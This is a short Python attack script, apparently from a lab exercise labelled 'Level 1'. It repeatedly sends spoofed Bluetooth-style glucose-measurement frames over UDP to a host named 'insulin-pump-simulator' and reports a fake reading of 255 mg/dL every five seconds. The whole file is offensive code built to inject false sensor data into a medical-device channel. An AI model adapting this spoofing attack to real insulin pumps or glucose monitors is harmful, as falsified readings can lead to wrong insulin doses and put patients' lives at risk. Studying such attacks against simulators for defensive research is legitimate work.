import socket
import time

PUMP_IP = "insulin-pump-simulator"
PUMP_PORT = 9999

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

mac_address = [0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF]
gatt_uuid = [0x2A, 0x18]
data_payload = [0xFF]

ble_frame = bytearray(mac_address + gatt_uuid + data_payload)

print(f"[Level 1] Sustained attack started on {PUMP_IP}:{PUMP_PORT}...")
print(f"[Level 1] Full frame ({len(ble_frame)} bytes): {ble_frame.hex()}")

try:
    while True:
        sock.sendto(ble_frame, (PUMP_IP, PUMP_PORT))
        print(f"[Level 1] Sent spoofed glucose: {data_payload[0]} mg/dL")
        time.sleep(5)
except KeyboardInterrupt:
    print("\n[Level 1] Attack stopped")
